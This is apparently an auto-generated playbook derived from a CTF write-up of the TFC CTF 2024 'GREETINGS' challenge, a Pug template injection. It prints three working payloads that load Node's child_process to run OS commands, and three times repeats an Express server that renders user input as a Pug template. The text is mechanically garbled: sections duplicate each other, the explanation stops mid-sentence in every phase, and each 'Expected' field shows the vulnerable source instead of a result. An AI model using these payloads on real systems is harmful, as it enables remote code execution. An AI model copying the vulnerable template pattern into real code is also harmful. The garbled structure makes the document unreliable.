# GREETINGS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2B62D9E5E61BCF4D`
> Repository: siunam321/CTF-Writeups
> Original path: TFC-CTF-2024/Web/GREETINGS/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/GREETINGS/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** TFC CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 234 solves / 50 points Author: @skyv3il Difficulty: Warmup Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 234 solves / 50 points Author: @skyv3il Difficulty: Warmup Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for GREETINGS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, file

## Phases

### exploitation: Exploitation

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is

Documented artifact:
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").exec('touch /tmp/pwned.txt')}()}

**Expected:** const express = require('express');
const pug = require('pug');

const app = express();
const port = 8000;

app.set('view engine', 'pug');
app.set('views', './views');

app.get('/', (req, res) => {
    res.render('index');
});

app.get('/result', (req, res) => {
    // Get the username from the query string
    const username = req.query.username || 'Guest';

    // Vulnerable Implementation
    const templateString = `
doctype html
html(lang="en")
  head
    meta(charset="UTF-8")
    meta(name="viewport" content="width=device-width, initial-scale=1.0")
    title Result
    style.
      [...CSS stuff...]
  body
    .container
      h1 Welcome ${username}!
      p Give me a username and I will say hello to you.
    `;

    // Render the template without compiling
    const output = pug.render(templateString);

    // Send the rendered HTML as the response
    res.send(output);
});

app.listen(port, () => {
  console.log(`Server is running at http://localhost:${port}`);
});

### exploitation: Exploitation (command 2)

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is

Documented artifact:
#{global.process.mainModule.constructor._load("child_process").exec('id')}

**Expected:** const express = require('express');
const pug = require('pug');

const app = express();
const port = 8000;

app.set('view engine', 'pug');
app.set('views', './views');

app.get('/', (req, res) => {
    res.render('index');
});

app.get('/result', (req, res) => {
    // Get the username from the query string
    const username = req.query.username || 'Guest';

    // Vulnerable Implementation
    const templateString = `
doctype html
html(lang="en")
  head
    meta(charset="UTF-8")
    meta(name="viewport" content="width=device-width, initial-scale=1.0")
    title Result
    style.
      [...CSS stuff...]
  body
    .container
      h1 Welcome ${username}!
      p Give me a username and I will say hello to you.
    `;

    // Render the template without compiling
    const output = pug.render(templateString);

    // Send the rendered HTML as the response
    res.send(output);
});

app.listen(port, () => {
  console.log(`Server is running at http://localhost:${port}`);
});

### exploitation: Exploitation (command 3)

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is

Documented artifact:
#{global.process.mainModule.constructor._load("child_process").execSync('id')}

**Expected:** const express = require('express');
const pug = require('pug');

const app = express();
const port = 8000;

app.set('view engine', 'pug');
app.set('views', './views');

app.get('/', (req, res) => {
    res.render('index');
});

app.get('/result', (req, res) => {
    // Get the username from the query string
    const username = req.query.username || 'Guest';

    // Vulnerable Implementation
    const templateString = `
doctype html
html(lang="en")
  head
    meta(charset="UTF-8")
    meta(name="viewport" content="width=device-width, initial-scale=1.0")
    title Result
    style.
      [...CSS stuff...]
  body
    .container
      h1 Welcome ${username}!
      p Give me a username and I will say hello to you.
    `;

    // Render the template without compiling
    const output = pug.render(templateString);

    // Send the rendered HTML as the response
    res.send(output);
});

app.listen(port, () => {
  console.log(`Server is running at http://localhost:${port}`);
});

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TFC-CTF-2024/Web/GREETINGS/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/GREETINGS/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
